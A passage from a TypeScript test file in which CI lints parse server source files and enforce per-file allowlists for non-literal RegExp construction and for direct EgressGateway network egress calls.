    /Raise the run budget/,
  )
  storage.command({ requestId: randomUUID(), runId, action: 'raise_budget', budgetUsd: 10.0, resume: true })
  assert.equal(storage.run(runId).status, 'running')
  assert.equal(storage.run(runId).budgetUsd, 10.0)
})

// ============================================================================
// 11. WS-20 CI AST Lints (Non-Literal RegExp & EgressGateway Confinement)
// ============================================================================

function walkServerTsFiles(dir: string): string[] {
  const out: string[] = []
  for (const entry of readdirSync(dir, { withFileTypes: true })) {
    const full = join(dir, entry.name)
    if (entry.isDirectory()) {
      out.push(...walkServerTsFiles(full))
    } else if (entry.name.endsWith('.ts') || entry.name.endsWith('.tsx')) {
      out.push(full)
    }
  }
  return out.sort()
}

// Both WS-20 lints visit the same `src/server/` tree: parse each file once and share the ASTs.
type ParsedServerFile = { readonly rel: string; readonly sf: ts.SourceFile }
let parsedServerFiles: readonly ParsedServerFile[] | undefined
function serverSourceFiles(repoRoot: string): readonly ParsedServerFile[] {
  parsedServerFiles ??= walkServerTsFiles(join(repoRoot, 'src', 'server')).map(full => ({
    rel: full.slice(repoRoot.length + 1).replace(/\\/g, '/'),
    sf: ts.createSourceFile(full, readFileSync(full, 'utf8'), ts.ScriptTarget.Latest, true),
  }))
  return parsedServerFiles
}

test('WS-20 AST lint: zero unallowlisted non-literal RegExp calls in src/server/', () => {
  const repoRoot = resolve(import.meta.dirname, '..')
  // Allowlist paths resolve through the W0-A move ledger (`scripts/path-moves.json`), so ledger-recorded
  // moves keep their allowance (counts conserved per ledger-linked group) without manual desync.
  const moveLedger = loadMoveLedger(repoRoot)

  // Core regex/redaction/escaped-literal modules allowed to construct RegExp instances.
  const coreAllowlist = new Set([
    'src/server/safe-regex.ts',
    'src/server/redact.ts',
    'src/server/approval-pattern.ts',
  ])

  // Escaped-literal / static-.source / numeric-template builders + shrinking pending-WS caps.
  // Any NEW file or count increase fails immediately so untrusted dynamic regexes cannot creep in.
  const perFileMaxNonLiteralCounts: Record<string, number> = {
    'src/server/broker.ts': 1,
    'src/server/composite-receipt.ts': 3,
    'src/server/deterministic-engine.ts': 2,
    'src/server/discovery/providers/phase0-recon.ts': 1,
    'src/server/oracle-invariants.ts': 4,
    'src/server/patch-workflow.ts': 1,
    'src/server/proof-receipt.ts': 2,
    'src/server/replay-verifier.ts': 1,
    'src/server/v8-oracle-hydrate.ts': 1,
  }

  const hitsByFile = new Map<string, string[]>()
  for (const { rel, sf } of serverSourceFiles(repoRoot)) {
    if (aliasMatches(rel, moveLedger, alias => coreAllowlist.has(alias))) continue
    const visit = (node: ts.Node) => {
      if (
        (ts.isNewExpression(node) || ts.isCallExpression(node)) &&
        ts.isIdentifier(node.expression) &&
        node.expression.text === 'RegExp'
      ) {
        const arg0 = node.arguments?.[0]
        const isStaticLiteral = arg0 !== undefined && (ts.isStringLiteral(arg0) || ts.isNoSubstitutionTemplateLiteral(arg0))
        if (!isStaticLiteral) {
          const { line } = sf.getLineAndCharacterOfPosition(node.getStart(sf))
          const list = hitsByFile.get(rel) ?? []
          list.push(`${rel}:${line + 1}: ${node.getText(sf).replace(/\s+/g, ' ').slice(0, 100)}`)
          hitsByFile.set(rel, list)
        }
      }
      ts.forEachChild(node, visit)
    }
    visit(sf)
  }

  const violations: string[] = []
  const hitCounts = Object.fromEntries([...hitsByFile].map(([rel, hits]) => [rel, hits.length]))
  for (const v of evaluateAliasedCountBaseline(hitCounts, perFileMaxNonLiteralCounts, moveLedger)) {
    const hits = v.group.flatMap(rel => hitsByFile.get(rel) ?? [])
    violations.push(`${v.group.join(' + ')} has ${v.actual} non-literal RegExp calls (allowed <= ${v.allowed}):\n  ${hits.join('\n  ')}`)
  }
  assert.deepEqual(
    violations,
    [],
    `Unallowlisted non-literal RegExp call(s) detected in src/server/:\n${violations.join('\n')}`,
  )
})

test('WS-20 AST lint: EgressGateway direct egress* and loopback-proxy usage stays confined to allowlisted modules', () => {
  const repoRoot = resolve(import.meta.dirname, '..')
  // Allowlist paths resolve through the W0-A move ledger (`scripts/path-moves.json`) so
  // ledger-recorded moves keep their allowance without manual desync.
  const moveLedger = loadMoveLedger(repoRoot)

  // Direct EgressGateway.egress* transport calls are strictly confined to broker/gateway/provider
  // (verify-rpc.ts has strictly 0 allowed bypasses after C-1 broker HTTP/2 migration).
  const egressCallAllowlist: Record<string, number> = {
    'src/server/egress-gateway.ts': Number.POSITIVE_INFINITY,
    'src/server/boundary/egress/spi.ts': Number.POSITIVE_INFINITY,
    // The one pinned HTTP/1.1 dial; every other broker route opens its wire through `egress/wire-stream.ts`.
    'src/server/broker.ts': 1,
    'src/server/runtime/llm/provider.ts': 1,
    'src/server/runtime/llm/provider-wire-fetch.ts': 1,
    'src/server/verify-rpc.ts': 0,
    'src/server/app/update-check.ts': 1,
    'src/server/app/rpc/lab.ts': 1,
    'src/server/boundary/transport/origin-recovery-probe.ts': 1,
    'src/server/orchestration/telemetry/telemetry.ts': 1,
    'src/server/scheduler/slack-delta-alert.ts': 1,
  }

  const loopbackProxyAllowlist = new Set(
    [
      'src/server/egress-gateway.ts',
      'src/server/boundary/egress/spi.ts',
      'src/server/scoped-browser.ts',
    ].flatMap(p => expandPathAliases(p, moveLedger)),
  )

  // Named `egress*` imports count when the relative specifier resolves (from the importer) to any lineage
  // alias of the gateway module, so ledger-recorded moves (e.g. boundary/egress/gateway.ts) stay covered.
  const gatewayPaths = new Set(expandPathAliases('src/server/egress-gateway.ts', moveLedger))
  const importsGateway = (importerRel: string, specifier: string): boolean => {
    if (!specifier.startsWith('./') && !specifier.startsWith('../')) return false
    const joined = posix.normalize(posix.join(posix.dirname(importerRel), specifier))
    return gatewayPaths.has(/\.[cm]?tsx?$/.test(joined) ? joined : `${joined.replace(/\.[cm]?js$/, '')}.ts`)
  }

  const egressHits = new Map<string, string[]>()
  const violations: string[] = []

  for (const { rel, sf } of serverSourceFiles(repoRoot)) {

    const recordMember = (memberName: string, node: ts.Node) => {
      const { line } = sf.getLineAndCharacterOfPosition(node.getStart(sf))
      if (memberName.startsWith('egress')) {
        const list = egressHits.get(rel) ?? []
        list.push(`${rel}:${line + 1}: EgressGateway.${memberName}`)
        egressHits.set(rel, list)
      } else if (memberName === 'createLoopbackProxy' && !loopbackProxyAllowlist.has(rel)) {
        violations.push(`${rel}:${line + 1}: unallowlisted EgressGateway.createLoopbackProxy usage`)
      }
    }

    const visit = (node: ts.Node) => {
      if (
        ts.isImportDeclaration(node) &&
        ts.isStringLiteral(node.moduleSpecifier) &&
        importsGateway(rel, node.moduleSpecifier.text) &&
        node.importClause?.namedBindings &&
        ts.isNamedImports(node.importClause.namedBindings)
      ) {
        for (const el of node.importClause.namedBindings.elements) {
          if (el.isTypeOnly) continue
          const importedName = (el.propertyName ?? el.name).text
          if (importedName.startsWith('egress') || importedName === 'createLoopbackProxy') {
            recordMember(importedName, el)
          }
        }
      } else if (
        ts.isPropertyAccessExpression(node) &&
        ts.isIdentifier(node.expression) &&
        node.expression.text === 'EgressGateway'
      ) {
        recordMember(node.name.text, node)
      } else if (
        ts.isElementAccessExpression(node) &&
        ts.isIdentifier(node.expression) &&
        node.expression.text === 'EgressGateway' &&
        ts.isStringLiteral(node.argumentExpression)
      ) {
        recordMember(node.argumentExpression.text, node)
      } else if (
        ts.isVariableDeclaration(node) &&
        ts.isObjectBindingPattern(node.name) &&
        node.initializer &&
        ts.isIdentifier(node.initializer) &&
        node.initializer.text === 'EgressGateway'
      ) {
        for (const el of node.name.elements) {
          const propName = el.propertyName
            ? (ts.isIdentifier(el.propertyName) ? el.propertyName.text : '')
            : (ts.isIdentifier(el.name) ? el.name.text : '')
          if (propName) recordMember(propName, el)
        }
      }
      ts.forEachChild(node, visit)
    }
    visit(sf)
  }

  const egressHitCounts = Object.fromEntries([...egressHits].map(([rel, hits]) => [rel, hits.length]))
  for (const v of evaluateAliasedCountBaseline(egressHitCounts, egressCallAllowlist, moveLedger)) {
    const hits = v.group.flatMap(rel => egressHits.get(rel) ?? [])
    violations.push(`${v.group.join(' + ')} has ${v.actual} direct EgressGateway.egress* call(s) (allowed <= ${v.allowed}):\n  ${hits.join('\n  ')}`)
  }
  assert.deepEqual(
    violations,
    [],
    `Unallowlisted EgressGateway direct egress* bypass detected:\n${violations.join('\n')}`,
  )
})
